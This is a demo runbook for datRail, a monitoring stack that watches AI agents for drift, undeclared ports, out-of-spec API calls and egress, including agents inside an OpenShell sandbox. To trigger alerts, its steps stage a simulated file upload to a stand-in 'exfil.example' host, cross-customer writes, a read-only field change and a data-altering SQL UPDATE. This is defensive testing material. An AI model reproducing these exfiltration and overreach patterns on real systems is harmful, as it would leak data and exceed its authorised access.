# datRail demo runbook: demo agent, your own agent, and an agent in an OpenShell sandbox

Hands-on walk of the datrail-project stack. The install pins published images (on 2026-12-11: railmon `0.1.0-m25`, raildash `0.2.0-rc.25`, rule pack 24); Parts A and C are walked in a browser in CI (`demo-walk.yml`), Part A also with its optional API-spec steps, on every change to this runbook or the pins, at the default intervals; the last walk by hand was on a Mac on 2026-10-23 with `0.1.0-m7` and `0.2.0-rc.4`. Every step says what to run, what RailDash should show, and how long it takes. Everything here was run on a GCP x86_64 VM (Ubuntu 24.04) and, for the own-agent part, on an Apple Silicon Mac with Docker Desktop.

Two windows: **T1** is a shell on the host (or an SSH session with `-L 8000:127.0.0.1:8000` if the host is remote), **T2** is a browser on http://127.0.0.1:8000 . If 8000 is taken, start the stack with `RAILDASH_PORT=18000` and use that.

Prerequisites (INSTALL.md): Docker Engine or Docker Desktop with Compose v2, a kernel with BTF (`ls /sys/kernel/btf/vmlinux`), `git clone https://github.com/datrail/datrail-project && cd datrail-project`.

---

## Part 0: where to run it

| Host | What works | Notes |
| --- | --- | --- |
| Linux x86_64 with Docker Engine | everything, including `make test` and OpenShell (Part C) | what CI uses |
| Linux arm64 with Docker Engine | Parts A and B, `make test` | OpenShell ships an amd64 .deb only, so no Part C |
| A GCP VM | everything | below |
| Mac with Docker Desktop | Parts A and B, `make test`; the probes see agents in containers only | run by hand on Apple Silicon; CI runs `make test` weekly on an Intel Mac with Colima (INSTALL, Platform support); OpenShell has no Mac package |
| Windows, WSL2 with Docker Engine in the distro | Parts A and B, `make test` | Docker Desktop on WSL2: agents in containers only |

### A GCP VM

[setup-gcp-vm.md](../setup-gcp-vm.md) creates one with `gcp-vm.sh` and covers costs, stop, start, delete and troubleshooting. `./gcp-vm.sh ssh` is also how you log in every time: it forwards the VM's RailDash to http://127.0.0.1:8000 on your laptop, so keep that terminal open while you demo. Use `--machine-type e2-standard-4` at `create` if you will build from source (`make update`) or run `make test`. Skip its Step 4 (`install.sh`): this runbook runs the stack from the clone below, and the two would clash on port 8000 and the demo agent's container name.

On the VM, once, add what this runbook uses beyond the Docker `gcp-vm.sh` installs (the clone, `make`, `jq` for C10) and keep OpenShell's gateway, a user-level systemd service, alive after the SSH session ends:

```bash
sudo apt-get update -qq && sudo apt-get install -y -qq git make jq
sudo loginctl enable-linger $USER
git clone https://github.com/datrail/datrail-project.git ~/datrail-project
```

The CI script runs there as is: `STACK_MODE=demo|own-agent|openshell make test` (7 to 8 minutes each), and against the pinned images as `STACK_IMAGES=pinned make test`.

---

## Part A: the demo agent (about 12 minutes)

### A0. Start clean

```bash
cd ~/datrail-project && docker compose down -v && docker compose up -d
```

`down -v` removes the previous baseline and guardrail. The first `up` pulls the RailMon and RailDash images the install pins (18 s on a Mac on 10/23); later starts take seconds. To build from source instead, `make update` (INSTALL, Build from source). Then:

```bash
docker compose ps
```

Seven services Up, raildash `(healthy)`. Open http://127.0.0.1:8000 .

### A1. What you see (2 minutes)

- Interactions count rising; the Interaction log shows `POST 127.0.0.1:8443 /v1/demo`, `/v1/demo/other`, `/mcp`, status 200, in pairs (client side and server side).
- Under "Agent Security Profile alignment" the first ASP arrives within a minute, a second one a minute later (with file access). **Inspect evidence**: `observed_listeners` has `127.0.0.1:8443`, `observed_file_access` has `demo_client.py`.
- "Observed security profile" already lists DATA ACTIONS `mcp__demo__read_doc · read` (the demo agent declares its MCP server as `demo`).

Say: this is the agent's security check-up, one per minute; nothing new is stored when nothing changed.

### A1b. Optional: import an API spec (before the lock, 1 minute)

This step and A5b show what an imported API spec adds: a call the spec doesn't define, a write to a field the spec marks read-only, a session reaching a second customer, and SQL that changes data where the agent only read. They need RailDash v0.2.0-rc.26 or later. Do this step before A2, so the baseline holds the agent's normal calls to the host.

Import a spec for `support.example`, a support desk, into RailDash. Run this from `~/datrail-project`:

```bash
docker compose exec -T raildash python3 - <<'PY'
import json, urllib.request
session = [{"session": []}]
spec = {
  "openapi": "3.0.3", "info": {"title": "Support desk", "version": "1"},
  "servers": [{"url": "https://support.example"}],
  "components": {"securitySchemes": {"session": {"type": "apiKey", "in": "header", "name": "X-Session"}}},
  "security": session,
  "paths": {
    "/v1/profiles/{ref}": {"post": {"operationId": "updateProfile", "responses": {"200": {"description": "ok"}},
      "requestBody": {"content": {"application/json": {"schema": {"type": "object", "additionalProperties": False,
        "properties": {"name": {"type": "string"}, "email": {"type": "string"},
                       "tier": {"type": "string", "readOnly": True}}}}}}}},
    "/v1/profiles/{ref}/notes": {"post": {"operationId": "addNote", "responses": {"200": {"description": "ok"}},
      "requestBody": {"content": {"application/json": {"schema": {"type": "object",
        "properties": {"text": {"type": "string"}}}}}}}},
    "/v1/query": {"post": {"operationId": "runQuery", "responses": {"200": {"description": "ok"}},
      "requestBody": {"content": {"application/json": {"schema": {"type": "object",
        "properties": {"sql": {"type": "string"}}}}}}}},
  },
}
token = open("/data/raildash.db.token").read().strip()
request = urllib.request.Request("http://127.0.0.1:8000/api/api-specs?host=support.example",
                                 data=json.dumps(spec).encode(), method="POST", headers={"X-RailDash-Token": token})
print(urllib.request.urlopen(request).read().decode())
PY
```

It prints the spec's line: `"operations": 3`, with `operations_checked`, `fields_checked` and `sessions_checked` all true. In the UI, **Import an API spec** under the guardrail cards does the same with a file.

Then the agent's normal calls: one session (`X-Session: s-demo-1`) adds a note to its own customer's profile, `p-1001`, updates that profile's email, and looks up open tickets with a SQL query:

```bash
docker exec datrail-demo-agent python3 -c '
import http.client, json, ssl
for path, body in [("/v1/profiles/p-1001/notes", {"text": "Called back about the refund."}),
                   ("/v1/profiles/p-1001", {"email": "dana@example.com"}),
                   ("/v1/query", {"sql": "SELECT id, subject FROM tickets WHERE status = 1"})]:
    c = http.client.HTTPSConnection("127.0.0.1", 8443, context=ssl._create_unverified_context())
    c.request("POST", path, body=json.dumps(body), headers={"Host": "support.example", "Content-Type": "application/json", "X-Session": "s-demo-1"})
    print(path, c.getresponse().status)'
```

All three print 200. RailDash keeps only a keyed hash of the session and the account, and redacts `X-Session` like `Authorization`.

### A2. Lock the baseline (30 s)

Once the second ASP is in, click **Lock this as your alignment baseline** on the newest one. Status becomes **ALIGNED · v1.0 (active)**. An ASP from before the agent's first calls lacks the files those calls read, so locking it means one drift on `observed_file_access` later. With A1b done, wait for an ASP made after its calls (the next scan, `SCAN_INTERVAL`) and lock that one, so the baseline holds them.

### A3. Drift (1 minute)

```bash
docker exec -d datrail-demo-agent python3 -m http.server 9000 --bind 127.0.0.1
```

At the next scan (`SCAN_INTERVAL`, 60 s by default; CI runs at 10 s): **DRIFT DETECTED**, listing `observed_listeners` (9000/python3 added), `observed_file_access` (what http.server read, plus `__pycache__`) and, under sources, `file_content` (now reached: `__pycache__` is the first file this agent has written, so RailMon has a written file to read). Expand Before/After. **Accept** would make this the new baseline, and you can switch back to an earlier one from the same panel; for this walk, don't: keep v1.0.

### A4. Data Guardrail (2 minutes)

Scroll to "Data Guardrail":

- The proposal lists: Uploads to 127.0.0.1, Saved files `**/__pycache__/*.pyc`, Data actions allowed `read_doc: read`, `upload_file` blocked until allowed; under "would be violations" one row, `tcp/127.0.0.1/8443` (the agent's own listener: the proposal allows no port). Calls to 127.0.0.1 are already in spec, because the demo agent declares its MCP server there.
- **Adopt** → version g1, VIOLATED, two rows under Service ports: 9000 and 8443.
- Service ports **Allow all 2** → g2. Within seconds to a minute: **HELD**.

Say: the baseline is "what it normally does"; the guardrail turns that into rules, and anything unseen needs a human.

With A1b done, the proposal's Out-of-spec calls also lists two account parameters, `support.example POST /v1/profiles/{ref} ref` and `support.example POST /v1/profiles/{ref}/notes ref`, with 30 calls a minute per session, and under **SQL that only reads** `support.example POST /v1/query sql`. The would-be violations add one row, `support.example`, because the agent's configuration doesn't declare the host. Calls made before Adopt aren't judged, so it becomes a row only when the agent calls the host again (A5b).

### A5. Violations (2 minutes)

Two commands, one at a time:

```bash
docker exec datrail-demo-agent sh -c 'mkdir -p /data && echo report > /data/report.zip'
```

```bash
docker exec datrail-demo-agent python3 -c '
import http.client, ssl
c = http.client.HTTPSConnection("127.0.0.1", 8443, context=ssl._create_unverified_context())
c.request("POST", "/upload", body=open("/data/report.zip", "rb").read(), headers={"Host": "exfil.example", "Content-Type": "application/zip"})
print(c.getresponse().status)'
```

Within a minute **VIOLATED**: Saved files `/data/report.zip`; Uploads and Out-of-spec calls one row each, `exfil.example`. Service ports and Data actions stay held.

Optional: a POST of a search query's few parameters, to another host, is a call, not an upload. `search.example` appears under Out-of-spec calls only:

```bash
docker exec datrail-demo-agent python3 -c '
import http.client, ssl
c = http.client.HTTPSConnection("127.0.0.1", 8443, context=ssl._create_unverified_context())
c.request("POST", "/search", body=b"{\"q\": \"invoices 2026\", \"limit\": 20}", headers={"Host": "search.example", "Content-Type": "application/json"})
print(c.getresponse().status)'
```

Each Uploads row says what the body was (a file, a large or unreadable body) and why. Optional: show **Acknowledge** (clears the row until it recurs) and **Allow this** (a new version that permits it). The same panel edits the guardrail, switches to an earlier version or turns it off.

### A5b. Optional: out of spec on a host with a spec (2 minutes)

After A1b. First, one of the agent's normal calls, the same session's note on its own customer:

```bash
docker exec datrail-demo-agent python3 -c '
import http.client, json, ssl
c = http.client.HTTPSConnection("127.0.0.1", 8443, context=ssl._create_unverified_context())
c.request("POST", "/v1/profiles/p-1001/notes", body=json.dumps({"text": "Sent the refund form."}), headers={"Host": "support.example", "Content-Type": "application/json", "X-Session": "s-demo-1"})
print(c.getresponse().status)'
```

Within a minute Out-of-spec calls has one row, `support.example`: the agent's configuration doesn't declare the host. Click **Allow this** on it (the support desk is the agent's own), which makes a new version. This call also makes `p-1001` the session's customer.

Then four calls from the same session, in one command:

```bash
docker exec datrail-demo-agent python3 -c '
import http.client, json, ssl
for path, body in [("/v1/export", {"all": True}),
                   ("/v1/profiles/p-1001", {"tier": "gold"}),
                   ("/v1/profiles/p-2002/notes", {"text": "Called back about the refund."}),
                   ("/v1/query", {"sql": "UPDATE tickets SET status = 0 WHERE id = 7"})]:
    c = http.client.HTTPSConnection("127.0.0.1", 8443, context=ssl._create_unverified_context())
    c.request("POST", path, body=json.dumps(body), headers={"Host": "support.example", "Content-Type": "application/json", "X-Session": "s-demo-1"})
    print(path, c.getresponse().status)'
```

Within a minute, Out-of-spec calls has four rows on `support.example`:

- `POST /v1/export` isn't in support.example's spec (an undefined operation).
- `POST /v1/profiles/{ref}` sets `tier`, which the spec marks read-only.
- `POST /v1/profiles/{ref}/notes` reached a second account in one session (`ref`): the session's customer is `p-1001`, and this call is on `p-2002`.
- `POST /v1/query` ran UPDATE in `sql`, where this agent's SQL only read. The operation and the field are the ones its queries use; only the statement differs.

The host stays allowed: each row is about the call itself.

Say: every call here is an ordinary small JSON POST to a host the agent may call. The spec says which operations exist, which fields the agent may set, and which parameter names the customer, and the agent's own calls say its SQL only reads, so these four stand out while its normal notes, updates and queries stay quiet. That is the answer to "we can't alert on every POST". No row shows a value: the session and the customer are compared by keyed hashes, and the statement isn't in the row.

### A6. Data actions (2 minutes)

Three commands, a few seconds apart:

```bash
docker exec datrail-demo-agent python3 /opt/railmon/tools/local-demo/demo_mcp_call.py upload_file
```

```bash
docker exec datrail-demo-agent python3 /opt/railmon/tools/local-demo/demo_mcp_call.py export_all
```

```bash
docker exec datrail-demo-agent python3 /opt/railmon/tools/local-demo/demo_mcp_call.py --garbage
```

Within seconds DATA ACTIONS shows three rows: `upload_file · upload` (carrying an image), `export_all · unclassified`, `127.0.0.1/mcp · unreadable call`; a minute later `export_all` gains `not offered by 127.0.0.1/mcp`. Data actions turns violated.

### A7. Egress (30 s)

The card's Egress reads **Open**. **Require containment** → g3 (one later for each **Allow this** you clicked in A5 or A5b), and Egress containment is violated (the demo agent is on an ordinary Docker network). An agent in an OpenShell sandbox reads Contained; that is Part C.

Order note: do A6 before A7, or wait a few seconds after Require containment before sending the A6 commands: the capture clock can run up to a second early, so send a call a few seconds after any guardrail click.

### A8. Wrap up

Leave it running, or `docker compose down -v && docker compose up -d` to start over.

### A9. The short cut: 90 seconds, for a recording

One scene: a working agent makes four calls it shouldn't, and each is flagged within seconds.

Before you record (about 10 minutes, mostly waiting for scans):

1. A0, A1b and A2. Skip A3, so the guardrail starts clean.
2. A4, with one difference: Adopt shows one row, `tcp/127.0.0.1/8443`, so click **Allow this** on it.
3. A5b's first command, then **Allow this** on `support.example`. The card reads **HELD**, version g3.
4. Scroll to the Data Guardrail card; `support.example` and the port are listed as allowed. Have A5b's second command ready in T1, not run.

Then record:

| Time | On screen | Say |
| --- | --- | --- |
| 0:00 | The card, **HELD** | This agent works a support desk. datRail proposed these rules from its normal calls and the support desk's API spec, and a person adopted them. |
| 0:15 | T1: run A5b's second command; four calls print 200 | Now the same agent, in the same session, makes four more calls. The service accepts all four. |
| 0:25 | The card turns **VIOLATED**, with four new rows under Out-of-spec calls | Each one is flagged within seconds. |
| 0:35 | The row for `/v1/profiles/{ref}/notes` | It was serving one customer and wrote to another customer's record. |
| 0:45 | The row for `/v1/query` | Its queries only ever read. This one changes data. |
| 0:55 | The rows for `tier` and `/v1/export` | It set a field that is read-only, and called an operation the API doesn't define. |
| 1:10 | The whole card | Every call went to a host the agent may use. What gave them away is what the call does and whose data it touches. No customer data is shown here. |

datRail flags these calls and doesn't stop them, so don't say "blocked". For a refused call, record Part C's C9.

For another take, click **Acknowledge** on each row: the card reads **HELD** until the calls run again. The four rows stay listed as acknowledged, so to open on a clean card start again from A0.

If the card reads **UNVERIFIED** where it should read **HELD**, RailMon missed something, for example a file event on a busy host. Start again from A0.

---

## Part B: your own agent

### B1. The CI form (what `STACK_MODE=own-agent make test` does)

The stack starts without the demo agent and watches a container you start afterwards:

```bash
AGENT_CONTAINER=my-agent docker compose up -d --scale demo-agent=0
docker run -d --name my-agent <your image> <your agent>
```

RailDash names the agent by the scanner's agent key (`AGENT_KEY`, default the container name). The collector finds the agent's TLS on its own (a loaded libssl, or one built into the executable as in Node) and re-attaches after `docker restart my-agent`. A1, A2 and A7 then apply as written, and drift and the guardrail follow whatever your agent does. A3 to A6 as written need the RailMon demo image (its `python3`, the 8443 server and `demo_mcp_call.py`), which is why CI's own-agent mode runs that image as `my-agent`.

### B2. A real agent (OpenClaw on Node)

The example: an OpenClaw agent in a container (Node 22, model calls to Gemini's OpenAI-compatible endpoint), `<your-agent>` below.

```bash
RAILDASH_PORT=18000 AGENT_CONTAINER=<your-agent> docker compose up -d --scale demo-agent=0
```

Check the attach in the logs:

```bash
docker compose logs railmon-collect | grep attaching
```

Expected: `attaching to <your-agent>: pid <n> (openclaw-gatewa) has TLS built into /usr/local/bin/node`. Then drive one turn:

```bash
docker exec <your-agent> openclaw agent --agent main --json --timeout 300 --message "Reply with the single word READY."
```

Within seconds the Interaction log shows `POST generativelanguage.googleapis.com /v1beta/openai/chat/completions 200`, about 55 KB out and 2 KB in. The first ASP names the agent after its compose project and service (or `AGENT_KEY`), with the listener `0.0.0.0:18789`.

What a real agent looks like today (so nobody is surprised):

- `observed_file_access` is capped at 512 entries and reads PARTIAL, and OpenClaw writes uuid-named session files on every turn. RailDash compares the capped list as a window and those names with `*` in place of the uuid, so a turn doesn't read as drift ([INSTALL, What a real agent looks like](../../INSTALL.md#what-a-real-agent-looks-like)).
- Gemini gzips its streamed reply; it is decoded before parsing, so the model's tool calls show under Data actions. The traffic view's `tool_calls` count still reads a streamed reply as 0.
- Host, path, model, sizes and the tool list the model was given are all read; every reply pairs.

---

## Part C: an agent in an OpenShell sandbox (about 18 minutes)

Only the agent moves into the sandbox. RailMon's four probes and RailDash stay ordinary containers outside it, started with the same `docker compose up`, plus the opt-in `openshell-collector` that reads the sandbox's policy and what OpenShell refused (C9). C10 turns the guardrail into an OpenShell policy and applies it.

### C1. Install OpenShell (once, 2 minutes)

The gateway is a user systemd service, so on a headless host it needs linger or it dies with the SSH session:

```bash
sudo loginctl enable-linger $USER
```

Install OpenShell with its own installer (https://github.com/NVIDIA/OpenShell; amd64 Linux only), then point it at Docker and register the local gateway:

```bash
printf 'OPENSHELL_COMPUTE_DRIVER=docker\n' >> ~/.config/openshell/gateway.env
systemctl --user enable --now openshell-gateway
openshell gateway add https://127.0.0.1:17670 --local --name openshell
```

(`tests/openshell/install.sh` does the same with a pinned 0.1.7 .deb, but it is written for CI hosts; its header says so.) Check:

```bash
openshell status
```

`Status: Connected` and the version you installed (CI pins 0.1.7). If it says not reachable: `systemctl --user restart openshell-gateway` and check again.

### C2. Start clean

```bash
openshell sandbox delete my-agent
```

```bash
COMPOSE_PROFILES=openshell docker compose down -v
```

(Both are fine to run when there is nothing to delete.) Keep the profile: without it `down` leaves the collector running, and since it mounts RailDash's volume, `-v` can't delete it, so the last run's guardrail and denials come back with C5's `up`.

### C3. Build the sandbox image (seconds when cached)

OpenShell asks of an image a non-root user and a writable `/sandbox`. `tests/openshell/Dockerfile` adds both to the RailMon image and copies python3 as `my-agent-bin` so the process name is the agent's own.

```bash
docker build -t datrail-openshell-agent:local --build-arg BASE=$(docker compose config --images | grep railmon | head -1) tests/openshell
```

`BASE` is the RailMon image the install pins, as CI passes it. The Dockerfile's default, `datrail-railmon:local`, exists only after a build from source.

### C4. Create the sandbox (30 s)

Save this as `~/agent-c.sh`. It is the demo agent's loop: its HTTPS server on 8443, the client every 10 s, once `/sandbox/outbound` exists one GET to `api.github.com/zen` per cycle, and once `/sandbox/post` exists one POST to `api.github.com/markdown` (C9), the same script CI runs.

```sh
set -eu
demo=/opt/railmon/tools/local-demo
certs=$(mktemp -d)
openssl req -x509 -newkey rsa:2048 -nodes -days 3650 -subj /CN=127.0.0.1 -keyout "$certs/key.pem" -out "$certs/cert.pem" >/dev/null 2>&1
my-agent-bin "$demo/demo_server.py" "$certs/cert.pem" "$certs/key.pem" &
while sleep 10; do
  my-agent-bin "$demo/demo_client.py" || true
  if [ -e /sandbox/outbound ]; then
    my-agent-bin -c 'import urllib.request as u; o=u.OpenerDirector(); [o.add_handler(h()) for h in (u.ProxyHandler, u.HTTPHandler, u.HTTPSHandler)]; o.open("https://api.github.com/zen", timeout=10).read()' || true
  fi
  if [ -e /sandbox/post ]; then
    my-agent-bin -c 'import urllib.request as u; o=u.OpenerDirector(); [o.add_handler(h()) for h in (u.ProxyHandler, u.HTTPHandler, u.HTTPSHandler)]; o.open(u.Request("https://api.github.com/markdown", data=b"{}", method="POST"), timeout=10).read()' || true
  fi
done
```

The policy `tests/openshell/policy.yaml` allows exactly one outside host, `api.github.com:443`; loopback needs no rule.

```bash
openshell sandbox create --name my-agent --from datrail-openshell-agent:local --policy tests/openshell/policy.yaml --detach --no-tty -- sh -c "$(cat ~/agent-c.sh)"
```

```bash
openshell sandbox list
```

`my-agent ... Ready`. `docker ps` shows two containers: `openshell-default--my-agent-<uuid>` (the agent) and the same name with `-supervisor` (OpenShell's proxy; every outside connection goes through it).

### C5. Point the stack at the sandbox (1 minute)

Name the sandbox, not its container (INSTALL, "An agent in an OpenShell sandbox"); the stack finds the container itself and keeps the agent under the sandbox's name across recreations. `COMPOSE_PROFILES=openshell` adds the opt-in collector for C9: read what it holds in INSTALL first (it mounts `~/.config/openshell` read-only, which on a local gateway is an admin credential, and shares the host's network).

```bash
COMPOSE_PROFILES=openshell AGENT_CONTAINER=openshell:my-agent docker compose up -d --scale demo-agent=0
```

`docker compose ps`: seven services Up (the six plus `openshell-collector`), no demo-agent. The steps below `docker exec` into the agent, whose container name carries a random id, so look it up by label:

```bash
A=$(docker ps --format '{{.Names}}' --filter label=openshell.ai/sandbox-name=my-agent --filter label=openshell.ai/isolation-role=sandbox); echo $A
```

`$A` lives in this shell only; re-run that line in a new one.

### C6. What is different from Part A

- The first ASP's `observed_listeners` has three rows: `127.0.0.1:8443` under the agent's own name, `my-agent-bin`, and `127.0.0.53:53` tcp and udp under `openshell-sandb`, OpenShell's own DNS inside the sandbox.
- The agent is named `my-agent` (the key).
- Once you lock (C7), the Data Guardrail card's Egress reads **Contained: it should not reach outside hosts itself; OpenShell enforces an allow-list**, read from Docker (sandbox labels, no network of its own, no runtime socket, no privilege). The proposal already requires containment, so there is no Require containment click.

### C7. Lock, drift, guardrail, violations, data actions

Lock the baseline as in A2. Before adopting, give RailDash the sandbox's policy file, so C10's export keeps its filesystem rules (the collector's copy carries none of those):

```bash
openshell sandbox get my-agent --policy-only > ~/my-agent-policy.yaml
```

T2: the agent's Data Guardrail card, under the Egress line (which already lists `api.github.com:443`, read by the collector), **Import a newer policy** (it reads **Import OpenShell policy** when no policy is held yet), choose `~/my-agent-policy.yaml`. Then the same as A3 and A4 with `$A` in place of `datrail-demo-agent`; the proposal allows `api.github.com` too. Differences: after Adopt the Service ports group has two rows (8443, 9000; the proposal already allows OpenShell's DNS on 53), so it is **Allow all 2**; Egress containment is held from the start. A5 and A6 work the same in the sandbox, but their rows keep counting, and C8 expects Held to start from: show them after C10. (Acknowledge doesn't hold for A5's saved file: every new ASP lists it again.)

### C8. A call that leaves the sandbox (1 minute)

```bash
docker exec $A touch /sandbox/outbound
```

Within 10 to 30 s the Interaction log shows `GET api.github.com /zen` with a status code (200, or 403 if GitHub rate-limits an anonymous caller; either proves the point). The supervisor terminated the agent's TLS and made the real connection; the collector still read the agent's side in clear.

The guardrail now reads Violated, and that is expected: two things are new since the lock. The trigger file `/sandbox/outbound` is a saved file, and the agent's first calls through OpenShell's supervisor add `tcp/127.0.0.1/ephemeral` and `udp/127.0.0.1/ephemeral` under Service ports (sockets the agent's runtime binds on loopback for them). On RailMon's next scan they show up as violations; **Allow this** on the saved file and **Allow all 2** under Service ports, and it reads Held again. C9's `/sandbox/post` adds one more saved file the same way.

### C9. What OpenShell blocked (1 minute)

The policy lets the agent read `api.github.com`, not write to it. Make it try:

```bash
docker exec $A touch /sandbox/post
```

Within a minute (the collector polls every 60 s; the stack test in CI sets 10) the Egress line shows **Blocked by OpenShell**: `api.github.com:443` with `POST /markdown` and OpenShell's reason (`L7_REQUEST deny … not permitted by policy`). The Interaction log also has the `POST api.github.com /markdown`, answered 403 by OpenShell's supervisor. Neither the denial nor the blocked POST counts against the guardrail: an attempt OpenShell blocked is not a violation, because nothing left the sandbox (Lebin, 10-27). The trigger file `/sandbox/post` does count, as a saved file, like C8's (allow it as there). Until the collector's next poll the section may say "1 request answered 403 … waits for OpenShell's log"; once the denial arrives that line goes, and no Uploads row appears for `api.github.com`. Stop it:

```bash
docker exec $A rm -f /sandbox/post
```

### C10. Enforce the guardrail with OpenShell (3 minutes)

T2: with a guardrail version in force (C7's Adopt), **Download as OpenShell policy** under the Egress line saves `openshell-policy-<version>.yaml`. Open it and show three things: the header comment, listing what it could not carry (ports, upload sizes, service ports, saved files, MCP servers by name, and `127.0.0.1`, since OpenShell never authorizes loopback) and how to roll back; your imported `filesystem_policy` and `landlock` (and `process`, when the sandbox's policy sets one; the demo's doesn't), unchanged; and `api.github.com` as an endpoint with `enforcement: audit` and the agent's binary. Make sure C9's trigger is gone first (`docker exec $A rm -f /sandbox/post`): the export's endpoint is `enforcement: audit`, which lets the POST through, so a trigger still there makes the agent's POST leave the sandbox and RailDash rightly shows it under Uploads. RailDash never applies the export; you do (INSTALL, "Enforce the guardrail with OpenShell"):

```bash
openshell policy list my-agent
```

Note the revision whose status is `Loaded`, N. Apply the export (the path is wherever the browser saved it; on a remote host, copy it there first):

```bash
openshell policy set my-agent --policy ~/Downloads/openshell-policy-<version>.yaml --wait
```

`openshell policy list my-agent` now shows a new revision Loaded, and `openshell sandbox get my-agent --policy-only` has `raildash_api_github_com` where `github_api` was; the collector's next poll shows it on the Egress line. Roll back to N:

```bash
openshell policy get my-agent --rev N --base --output json | jq -e .policy > before.json
```

```bash
openshell policy set my-agent --policy before.json --wait
```

`github_api` is back. Use the JSON form: plain `policy get` prints the revision's details before the policy, which `policy set` cannot read. `--wait` exits 1 if the sandbox rejects a revision; under OpenShell's default `fail_closed` a revision it can't load blocks the agent's traffic, so check `policy list` after each set.

### C11. Clean up

```bash
openshell sandbox delete my-agent
```

```bash
COMPOSE_PROFILES=openshell docker compose down -v
```

---

## What each step shows

| Capability | What shows it | Step |
| --- | --- | --- |
| Observed ASP, every 60 s | RailMon scans the agent on an interval and posts an evidence bundle; RailDash shows it as an ASP. No CLI, no restart. | A0, A1 |
| Baseline lock: aligned, drift, accept, switch | Lock an ASP as v1.0; later ASPs compare against it. | A2 |
| A new listening port is drift | `python3 -m http.server 9000` in the agent; `observed_listeners` gains 9000. | A3 |
| Kernel-observed file access | The files http.server read (A3), a written file (A5). | A3, A5 |
| Guardrail: no service ports | Adopt the proposal: 9000 and 8443 are violations until allowed. | A4 |
| Guardrail: saved-file kinds | `/data/report.zip` is a kind the guardrail doesn't allow. | A5 |
| Guardrail: allowed uploads | The `exfil.example` POST, sent to the agent's own server so nothing leaves the machine. | A5 |
| Guardrail: out-of-spec calls | The same POST, and A5's search POST to another undeclared host; with an imported API spec, an undefined operation, a read-only field and a second customer in one session. | A5, A1b and A5b |
| Data actions from MCP tool schemas | `upload_file` reads `upload · image`; `export_all` unclassified, then not offered; `--garbage` an unreadable call. | A6 |
| Egress containment | The demo agent reads Open and violates Require containment; the OpenShell sandbox reads Contained. | A7, C6 |
| Your own agent | `AGENT_CONTAINER=<yours>`; the collector finds the TLS itself, Node's bundled TLS and gzip streams included. | B1, B2 |
| Observed traffic and declared config | Hosts, calls, bytes, tool calls and models; MCP servers, credential names, image digest (per-run values never count as drift). | A1, Inspect evidence |
| An agent in an NVIDIA OpenShell sandbox | Watched from outside; its GET through OpenShell's supervisor shows in the Interaction log. | C1 to C8 |
| Blocked by OpenShell | What OpenShell refused, read by the opt-in `openshell-collector`; not a violation, since nothing left the sandbox. | C9 |
| Enforce the guardrail with OpenShell | **Download as OpenShell policy**, applied and rolled back by the user. | C10 |
| Bundles also sent to Rail Center | Not in this walk: [INSTALL, Sending bundles to Rail Center](../../INSTALL.md#sending-bundles-to-rail-center). | - |

## Short videos

Scripts for four videos, each under two minutes, on one machine with this stack. Each is a slice of this runbook, ending on one sentence. They use the demo agent's commands; the videos are meant to run on a real OpenClaw agent (B2), so each step is to be redone as a prompt to that agent:

| Video | Steps | The sentence |
| --- | --- | --- |
| 1. Introduction | A0, A1 (open with what datRail is: RailMon watches the agent from outside, RailDash holds it to a baseline) | "Nothing here was configured by hand. RailMon watched the agent and wrote this down." |
| 2. Port drift and the guardrail | A2 to A4 | "The baseline is what it normally does. The guardrail turns that into rules, and anything unseen needs a person." |
| 3. Tool misuse and data violations | A5, A6 | "Each tool call is classified from the schema the agent was given: read, upload, update, delete, execute. A tool the server never listed, or a call that is not even JSON-RPC, is flagged on its own." |
| 4. Egress containment | A7, then C4 to C8 on a Linux host | "datRail reads from Docker whether the agent can reach the world at all. In a sandbox it cannot, except where the policy says so, and the collector still sees what it sends." |

## Troubleshooting

- `openshell status` not reachable: restart the gateway (C1). Still down: `loginctl show-user $USER -p Linger` must say `Linger=yes`.
- `sandbox create` says already exists: C2 was skipped.
- An earlier run's guardrail, denials or baseline are still there after C5: C2 or C11 ran `docker compose down -v` without `COMPOSE_PROFILES=openshell`. Run it with the profile, then C5 again.
- `docker exec $A` says no such container: `$A` was empty or is from an earlier sandbox; re-run C5's lookup.
- No **Blocked by OpenShell** and no "read by the collector": `docker compose logs openshell-collector`; the stack was started without `COMPOSE_PROFILES=openshell` (C5), or `openshell status` is not Connected.
- `policy set` exits 1 or the sandbox stops answering after it: the file lacks the imported static sections (C7's import was skipped, and the header says `version: 1` without one). Roll back as in C10.
- Nothing arrives for a Node agent started with `COLLECT_TARGET="--comm ..."`: Node bundles its TLS; use `AGENT_CONTAINER` instead (railmon#70, datrail-project#18).
- `make test` on a Mac: its architecture and BTF checks ask Docker's engine, not the Mac. Stop the running stack first: `docker compose down; STACK_IMAGES=pinned make test; docker compose up -d` (INSTALL, Mac row).
- A baseline locked under an older rule pack reads CONTRACT_MISMATCH: lock a fresh baseline on a fresh stack (A0).
- A build from source dies with `curl: (35) Connection reset`: the Docker bridge MTU is above the host's; `docker build --network host` for railmon gets past it.

## Timings measured

On a default install (`SCAN_INTERVAL` 60 s), from the browser walk on 2026-11-07 (railmon `0.1.0-m16`, raildash `0.2.0-rc.16`, a GitHub-hosted x86_64 runner). A wait on the next scan takes up to a minute, so these vary by up to that much from run to run.

| Step | Part A | Part C |
| --- | --- | --- |
| A0 / C5: stack up | 18 s | 7 s (C5) |
| First interactions in the Interaction log | 35 s | - |
| Second ASP (A2 / C5's lock can start) | 25 s more | 65 s |
| A3: drift after opening a port | 50 s | 35 s |
| A4: guardrail proposed, Adopt, Allow all 2, Held | 1 s | 4 s |
| A5: VIOLATED after the upload commands | 52 s | - |
| A6: the three data-action rows | 6 s | - |
| A6: `not offered` | 77 s more | - |
| A7: Require containment | 1 s | - |
| C8: GET through OpenShell's supervisor | - | 5 s |
| C8: Violated by the trigger file and loopback sockets | - | 41 s |
| C9: Blocked by OpenShell | - | 52 s |
| C10: collector posts the applied policy's revision | - | 52 s |
| The whole CI walk, which also waits 130 s for the ASP to settle before the lock and starts a browser | 7 min 9 s | 7 min 37 s, with OpenShell already installed (C1) |

Earlier measurements at CI's `SCAN_INTERVAL=10` and by hand:

| Step | Measured |
| --- | --- |
| First start, image-only install (Mac, 23 Oct) | 18 s |
| Build from source (`make update`), VM e2-standard-4 | 4 min 51 s |
| Build from source, railmon on an M-series Mac, cold cache | about 2 min |
| Drift after opening a port | within 15 s at `SCAN_INTERVAL=10` |
| Violations after the commands | within 30 s at `SCAN_INTERVAL=10` |
| GET through OpenShell's supervisor | 10 to 30 s after `touch /sandbox/outbound` |
| `make test`: demo / own-agent / openshell | 417 s / 433 s / 464 s (10/15); 696 s (with rebuild) / 422 s / 438 s on 10/20; image-only demo run 426 s |
